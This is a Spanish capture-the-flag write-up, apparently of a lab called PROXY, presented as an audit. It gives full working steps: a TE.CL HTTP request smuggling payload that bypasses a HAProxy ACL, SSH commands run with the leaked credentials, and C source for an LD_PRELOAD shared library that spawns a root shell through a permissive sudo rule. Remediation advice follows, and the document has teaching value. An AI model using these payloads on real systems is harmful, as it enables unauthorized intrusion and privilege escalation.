# PROXY — Writeup de auditoría de seguridad

**Laboratorio:** PROXY  
**Dificultad:** Insane (8 puntos)  
**Categoría:** Web Exploit · Reverse Proxy Analysis  
**Plataforma:** Whoami-Labs  
**Objetivo:** `172.17.0.2`  
**Fecha:** 19 de diciembre de 2026  
**Autor:** chifay  
**MITRE ATT&CK:** T1190 — Exploit Public-Facing Application  
**NIST:** SP-DEV-002 (Software Security Assessor)

**Flags obtenidas:**

```text
User: proxy{REDACTED}
Root: root{REDACTED}
```

*Las credenciales, hashes y el contenido de las flags han sido redactados en esta versión pública.*

---

## Resumen ejecutivo

La auditoría sobre `172.17.0.2` identificó una cadena de compromiso completa que combina una configuración insegura de FTP anónimo, un desajuste de parseo HTTP entre un proxy inverso HAProxy y su backend Flask, el acceso a un endpoint interno con credenciales de sistema y una escalada de privilegios local mediante `sudo` y `LD_PRELOAD`.

La secuencia de explotación fue:

1. **FTP anónimo (TCP/21):** el directorio `pub` expone `firewall_rules.bak`, que revela la dirección del backend (`HA_PROXY_BACKEND=127.0.0.1:5000`) y hashes de usuarios del sistema.
2. **HTTP Request Smuggling TE.CL (TCP/80):** el proxy bloquea el acceso directo a `/api/internal/backup_keys` con un `403`, pero interpreta `Transfer-Encoding: chunked` mientras que el backend confía en `Content-Length`. Una petición `POST` ambigua permite introducir una petición `GET` interna en el cuerpo y recuperar su respuesta.
3. **Acceso inicial (TCP/22):** el endpoint interno expone la contraseña del usuario `sys-admin`. Con ella se accede por SSH y se obtiene la flag de usuario.
4. **Escalada de privilegios:** `sudo -l` muestra que `sys-admin` puede ejecutar `/usr/bin/firewall-tester` como root sin contraseña y que `LD_PRELOAD` se conserva entre entornos (`env_keep+=LD_PRELOAD`). Se compila una biblioteca compartida propia, se carga en el proceso root y se obtiene una shell de root con la flag final.

| ID | Hallazgo | Severidad | CWE |
|---|---|---|---|
| F-01 | HTTP Request Smuggling TE.CL y bypass de ACL del proxy | Crítica | CWE-444 |
| F-02 | Endpoint interno sin autenticación expone credenciales | Crítica | CWE-306 / CWE-200 |
| F-03 | FTP anónimo con backup sensible de configuración | Alta | CWE-284 / CWE-200 |
| F-04 | Escalada de privilegios local vía `sudo` + `LD_PRELOAD` | Crítica | CWE-426 / CWE-269 |

---

## 1. Enumeración y superficie de ataque

### 1.1 Descubrimiento de puertos y servicios

Se realizó un escaneo completo de puertos TCP con detección de versiones y scripts por defecto:

```bash
nmap -sV -sC -Pn -p- --min-rate 3000 172.17.0.2 \
  | grep -E "^[0-9]+/tcp|^PORT|^Host is|^Not shown|^MAC|^Service Info|ftp-anon|http-title|http-server-header"
```

**Resultado:**

```text
PORT     STATE SERVICE    VERSION
21/tcp   open  ftp        vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp   open  ssh        OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http-proxy HAProxy http proxy 1.3.1 - 1.9.0
|_http-title: Sentinel Shield | Next-Gen Firewall Solutions
|_http-server-header: Vulnerable-Backend/1.0
8080/tcp open  http       Werkzeug httpd 2.0.3 (Python 3.10.12)
|_http-title: pfSense - Login
```

El puerto **8080** presentaba un formulario de login de "SentinelAdmin Console" sobre Werkzeug. Se descartó como señuelo y no formó parte de la cadena de explotación.

![Escaneo Nmap](evidencias/01_nmap.png)

### 1.2 Servicio web y pistas de arquitectura

La respuesta HTTP del puerto 80 confirmó la presencia de un proxy inverso delante de un backend propio:

```http
HTTP/1.1 200 OK
Server: Vulnerable-Backend/1.0
Content-Type: text/html
Content-Length: 10701
```

El código HTML de la portada (`Sentinel Shield`) contiene referencias directas a la arquitectura interna:

- Enlace visible a `/api/internal/backup_keys` en el pie de página ("Internal Key Repository").
- Texto descriptivo que menciona un motor basado en **HAProxy** y backends **Flask**.
- Mensajes del panel técnico: `Establishing HAProxy edge nodes...`, `Mounting internal Flask backends...` y `Applying strict Content-Length validation...`.
- La afirmación de que el tráfico externo a `/api/internal` es rechazado por los nodos perimetrales.

```bash
curl -sI http://172.17.0.2/ | head -5
curl -s http://172.17.0.2/ | grep -oE 'href="/[^"]+"' | sort -u
```

```text
href="/admin"
href="/api/internal/backup_keys"
```

### 1.3 FTP anónimo y backup de configuración

El servidor `vsftpd 3.0.5` permite autenticación anónima y expone el directorio `pub` con un archivo de configuración de firewall:

```bash
curl -s --user anonymous:anonymous ftp://172.17.0.2/
curl -s --user anonymous:anonymous ftp://172.17.0.2/pub/firewall_rules.bak \
  | grep -E "FIREWALL|admin_root|backup_user|HA_PROXY_BACKEND"
```

El archivo contiene hashes de contraseñas de sistema y, de mayor interés para la siguiente fase, la ubicación del backend:

```text
# FIREWALL BACKUP CONFIGURATION - v4.2
admin_root:[HASH_REDACTED]
backup_user:[HASH_REDACTED]
HA_PROXY_BACKEND=127.0.0.1:5000
```

Los hashes no fueron necesarios para completar la explotación, pero confirman que el backup debería estar protegido. La línea `HA_PROXY_BACKEND=127.0.0.1:5000` confirma que HAProxy reenvía las peticiones a un backend Flask local.

![FTP anónimo y firewall_rules.bak](evidencias/02_ftp_anon.png)

---

## 2. HTTP Request Smuggling TE.CL

### 2.1 Bloqueo del endpoint interno

El acceso directo al endpoint interno es bloqueado por el proxy con una respuesta generada por el propio HAProxy:

```bash
curl -si http://172.17.0.2/api/internal/backup_keys | head -8
```

```http
HTTP/1.0 403 Forbidden
Cache-Control: no-cache
Connection: close
Content-Type: text/html

<html><body><h1>403 Forbidden</h1>
Request forbidden by administrative rules.
</body></html>
```

El bloqueo se aplica en el proxy; el backend en `127.0.0.1:5000` sigue exponiendo el recurso si recibe una petición que no pase por la ACL.

![Reconocimiento web y bloqueo del endpoint interno](evidencias/03_web_acl.png)

### 2.2 Identificación del desajuste de parseo

Al enviar peticiones ambiguas con ambas cabeceras (`Content-Length` y `Transfer-Encoding: chunked`) se observó que:

- **HAProxy prioriza `Transfer-Encoding: chunked`.** Al colocar una segunda petición después del chunk terminal `0\r\n\r\n`, el proxy la interpretó como una nueva petición del cliente y la bloqueó con `403`.
- **El backend prioriza `Content-Length`.** Al enviar un cuerpo chunked con `Content-Length: 4`, el backend consumió únicamente los primeros 4 bytes (`5c\r\n`) como cuerpo y trató el resto como una nueva petición.

Esta discrepancia es explotable mediante **TE.CL**: la petición completa atraviesa el proxy como una única petición válida a `POST /`, mientras que el backend ve una segunda petición embebida en el cuerpo.

### 2.3 Payload y explotación

El payload construido por `scripts/smuggle_tecl.py` es:

```http
POST / HTTP/1.1
Host: 172.17.0.2
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

5c
GET /api/internal/backup_keys HTTP/1.1
Host: 172.17.0.2
X-Pad: AAAAAAAAAAAAAAAAAAAAAAA


0

```

Detalles del cálculo:

- El tamaño declarado del chunk es `0x5c` (92 bytes).
- La línea de tamaño `5c\r\n` ocupa exactamente **4 bytes**, que es el valor de `Content-Length`.
- El backend consume `5c\r\n` como cuerpo del `POST /` y comienza a leer en `GET /api/internal/backup_keys HTTP/1.1...`.
- HAProxy valida el cuerpo como chunked (92 bytes de datos + chunk terminal `0`), por lo que considera la petición legítima y la reenvía al backend.
- La petición `GET /carrier HTTP/1.1` fuerza la reutilización de la conexión con el backend y devuelve la respuesta pendiente de la petición smuggled.

La explotación se ejecutó con el script incluido:

```bash
python3 scripts/smuggle_tecl.py 172.17.0.2
```

**Resultado:**

```text
[*] Objetivo: http://172.17.0.2:80/
[*] Enviando POST / con Content-Length: 4 + Transfer-Encoding: chunked
[*] Chunk 0x5c (92 bytes) con GET /api/internal/backup_keys embebido
[+] Respuesta 1 (POST /): HTTP/1.1 200 OK
[+] Respuesta 2 (carrier /carrier -> smuggled): HTTP/1.1 200 OK
[+] Cuerpo de la respuesta interna:
{
  "status": "success",
  "message": "Internal keys accessed successfully.",
  "data": {
    "sys-admin_ssh_key": "-----BEGIN OPENSSH PRIVATE KEY-----\n[KEY_REDACTED_BY_SYSTEM]\n-----END OPENSSH PRIVATE KEY-----",
    "sys-admin_password": "[REDACTED]",
    "note": "Use these credentials to SSH into the box."
  }
}
```

![HTTP Request Smuggling TE.CL](evidencias/04_request_smuggling.png)

### 2.4 Credenciales internas exfiltradas

La respuesta del endpoint interno confirma el acceso no autorizado y entrega credenciales válidas para el sistema:

- Usuario: `sys-admin`
- Contraseña: `[REDACTED]`
- Clave SSH privada: presente en la respuesta, aunque redactada por el propio sistema (`[KEY_REDACTED_BY_SYSTEM]`).

La contraseña permitió autenticarse directamente por SSH en el puerto 22.

---

## 3. Acceso inicial y flag de usuario

Con las credenciales obtenidas se accedió por SSH y se enumeró el contexto del usuario:

```bash
sshpass -p '<PASSWORD>' ssh \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  sys-admin@172.17.0.2 'id; cat ~/user.txt; echo; sudo -l' 2>/dev/null
```

**Resultado:**

```text
uid=1000(sys-admin) gid=1000(sys-admin) groups=1000(sys-admin)
proxy{REDACTED}
Matching Defaults entries for sys-admin on proxy:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty, env_keep+=LD_PRELOAD

User sys-admin may run the following commands on proxy:
    (ALL) NOPASSWD: /usr/bin/firewall-tester
```

La flag de usuario es:

```text
proxy{REDACTED}
```

![Acceso SSH, flag de usuario y sudo -l](evidencias/05_ssh_user_flag.png)

---

## 4. Escalada de privilegios mediante LD_PRELOAD

### 4.1 Análisis de sudo

La salida de `sudo -l` muestra una configuración peligrosa:

- `env_reset` está activo, pero se añade explícitamente `env_keep+=LD_PRELOAD`.
- `sys-admin` puede ejecutar `/usr/bin/firewall-tester` como root sin contraseña (`NOPASSWD`).
- El binario se ejecuta con privilegios de root; si `LD_PRELOAD` se conserva, el cargador dinámico (`ld.so`) cargará la biblioteca indicada antes que las dependencias del programa.
- La versión de sudo observada en el sistema es `1.9.9`.

La combinación `sudo` + `env_keep+=LD_PRELOAD` + binario permitido ejecutado como root permite ejecutar código arbitrario en el contexto de root sin necesidad de contraseña.

### 4.2 Biblioteca compartida maliciosa

Se creó una biblioteca compartida con una función constructora que se ejecuta automáticamente al cargarse en el proceso root. El código fuente (`scripts/rootsh.c`) es:

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void init(void) {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    execl("/bin/sh", "sh", NULL);
}
```

Puntos clave:

- `__attribute__((constructor))` hace que `init()` se ejecute antes de `main()` cuando la biblioteca es cargada por el cargador dinámico.
- `unsetenv("LD_PRELOAD")` evita que la biblioteca se vuelva a cargar en el shell que se lanza a continuación.
- `setgid(0)` y `setuid(0)` aseguran los privilegios de root.
- `execl("/bin/sh", "sh", NULL)` reemplaza el proceso por una shell de root.

Compilación y transferencia al objetivo:

```bash
gcc -shared -fPIC -o /tmp/rootsh.so scripts/rootsh.c
sshpass -p '<PASSWORD>' scp \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  /tmp/rootsh.so sys-admin@172.17.0.2:/tmp/rootsh.so
```

![Compilación y carga de la biblioteca compartida](evidencias/06_ld_preload_build.png)

### 4.3 Obtención de root y flag final

Se ejecutó el binario permitido por `sudo` con `LD_PRELOAD` apuntando a la biblioteca:

```bash
printf 'id\ncat /root/root.txt\necho\nexit\n' | sshpass -p '<PASSWORD>' ssh \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  sys-admin@172.17.0.2 "sudo LD_PRELOAD=/tmp/rootsh.so /usr/bin/firewall-tester" \
  2>/dev/null
```

**Resultado:**

```text
uid=0(root) gid=0(root) groups=0(root)
root{REDACTED}
```

La flag de root es:

```text
root{REDACTED}
```

![Obtención de root y flag final](evidencias/07_root_flag.png)

---

## 5. Matriz de hallazgos y remediación

### F-01 — HTTP Request Smuggling TE.CL y bypass de ACL

- **Severidad:** Crítica
- **CWE:** CWE-444 (Inconsistent Interpretation of HTTP Requests)
- **Evidencia:** `evidencias/03_web_acl.png`, `evidencias/04_request_smuggling.png`
- **Descripción:** HAProxy y el backend interpretan de forma distinta los límites de una petición cuando coinciden `Content-Length` y `Transfer-Encoding`. Esto permite saltar la ACL de ruta del proxy y alcanzar endpoints internos.
- **Remediación:**
  - Rechazar en el proxy cualquier petición que incluya simultáneamente `Transfer-Encoding` y `Content-Length`.
  - Normalizar o reconstruir las peticiones HTTP/1.1 en el borde y evitar reenviar cabeceras ambiguas.
  - Actualizar HAProxy a una versión actual con validación estricta de mensajes HTTP.
  - No depender únicamente de ACL por ruta; aplicar autenticación y autorización en el backend.
  - Revisar la reutilización de conexiones hacia el backend y establecer límites de tamaño y tiempo.

### F-02 — Endpoint interno sin autenticación expone credenciales

- **Severidad:** Crítica
- **CWE:** CWE-306 (Missing Authentication for Critical Function), CWE-200 (Exposure of Sensitive Information)
- **Evidencia:** `evidencias/04_request_smuggling.png`
- **Descripción:** `/api/internal/backup_keys` devuelve credenciales de sistema y una clave SSH privada sin autenticación. La única protección era la ACL del proxy, superada mediante request smuggling.
- **Remediación:**
  - Exigir autenticación fuerte y autorización en todos los endpoints internos, incluyendo los accesibles solo desde la red local.
  - Segmentar el backend para que solo acepte tráfico autenticado del proxy (mTLS o token de servicio).
  - Eliminar secretos de las respuestas de diagnóstico y no almacenar credenciales en endpoints de backup.
  - Rotar inmediatamente la contraseña de `sys-admin` y la clave SSH expuesta.

### F-03 — FTP anónimo con backup sensible de configuración

- **Severidad:** Alta
- **CWE:** CWE-284 (Improper Access Control), CWE-200 (Exposure of Sensitive Information)
- **Evidencia:** `evidencias/02_ftp_anon.png`
- **Descripción:** El servicio FTP permite acceso anónimo y el directorio `pub` contiene `firewall_rules.bak`, con hashes de contraseñas y la dirección del backend interno (`127.0.0.1:5000`).
- **Remediación:**
  - Deshabilitar el acceso anónimo a FTP o restringirlo a una ubicación de solo lectura sin información sensible.
  - Eliminar backups y archivos de configuración de directorios públicos.
  - Restringir el servicio FTP a redes de gestión y sustituirlo por un protocolo cifrado (SFTP/FTPS).
  - Rotar credenciales y revisar los hashes expuestos.

### F-04 — Escalada de privilegios local vía `sudo` y `LD_PRELOAD`

- **Severidad:** Crítica
- **CWE:** CWE-426 (Untrusted Search Path) / CWE-269 (Improper Privilege Management)
- **Evidencia:** `evidencias/05_ssh_user_flag.png`, `evidencias/06_ld_preload_build.png`, `evidencias/07_root_flag.png`
- **Descripción:** La política de sudoers conserva `LD_PRELOAD` (`env_keep+=LD_PRELOAD`) y permite ejecutar `/usr/bin/firewall-tester` como root sin contraseña. La carga de una biblioteca compartida controlada por el usuario deriva en una shell de root.
- **Remediación:**
  - Eliminar `LD_PRELOAD` (y otras variables peligrosas como `LD_LIBRARY_PATH`) de `env_keep` en `/etc/sudoers` y archivos incluidos.
  - Revisar la política de sudoers y limitar los binarios ejecutables a aquellos estrictamente necesarios y sin capacidad de ejecución arbitraria.
  - Sustituir `/usr/bin/firewall-tester` por un wrapper con argumentos fijos y validación estricta.
  - Aplicar el principio de mínimo privilegio y auditar los cambios en sudoers.
  - Monitorizar la ejecución de `sudo` y la carga de bibliotecas en procesos privilegiados.

---

## 6. Mapeo MITRE ATT&CK y NIST

| Técnica / Control | ID | Aplicación en el escenario |
|---|---|---|
| Exploit Public-Facing Application | T1190 | HTTP Request Smuggling TE.CL contra HAProxy para alcanzar el endpoint interno |
| Valid Accounts | T1078 | Uso de las credenciales `sys-admin` obtenidas para acceder por SSH |
| Abuse Elevation Control Mechanism | T1548 | Abuso de una regla `sudo` permisiva (`NOPASSWD` + `env_keep+=LD_PRELOAD`) |
| Hijack Execution Flow: Dynamic Linker Hijacking | T1574.006 | Carga de una biblioteca compartida mediante `LD_PRELOAD` en un proceso root |

El ejercicio se alinea con **NIST SP-DEV-002 (Software Security Assessor)** en las fases de evaluación de vulnerabilidades, explotación controlada y documentación de hallazgos.

---

## 7. Evidencias y artefactos

### Capturas de evidencia

| Evidencia | Descripción |
|---|---|
| `evidencias/01_nmap.png` | Descubrimiento de puertos y servicios |
| `evidencias/02_ftp_anon.png` | FTP anónimo y extracción de `firewall_rules.bak` |
| `evidencias/03_web_acl.png` | Reconocimiento web y bloqueo `403` del endpoint interno |
| `evidencias/04_request_smuggling.png` | Explotación TE.CL y obtención de credenciales internas |
| `evidencias/05_ssh_user_flag.png` | Acceso SSH, flag de usuario y salida de `sudo -l` |
| `evidencias/06_ld_preload_build.png` | Código fuente, compilación y carga de la biblioteca compartida |
| `evidencias/07_root_flag.png` | Shell de root y flag final |
| `evidencias/08_validacion_flags.png` | Validación de ambas flags en la plataforma |

### Scripts

- `scripts/smuggle_tecl.py` — PoC de HTTP Request Smuggling TE.CL contra el proxy.
- `scripts/rootsh.c` — Código fuente de la biblioteca compartida para la escalada por `LD_PRELOAD`.

---

## 8. Conclusión

El laboratorio PROXY demuestra cómo una discrepancia de parseo HTTP entre un proxy inverso y su backend puede anular por completo una ACL perimetral. La falta de autenticación en el endpoint interno permitió convertir el request smuggling en acceso SSH con credenciales de sistema, y una política de `sudo` que preservaba `LD_PRELOAD` permitió escalar de `sys-admin` a `root` mediante una biblioteca compartida compilada por el atacante.

Las flags obtenidas fueron:

```text
proxy{REDACTED}
root{REDACTED}
```

Ambas flags fueron validadas correctamente en la plataforma:

![Validación de las flags en la plataforma](evidencias/08_validacion_flags.png)

La corrección debe abordar simultáneamente la normalización estricta de HTTP en el proxy, la autenticación de los endpoints internos, la eliminación de backups y servicios anónimos, y el endurecimiento de la configuración de `sudo`.
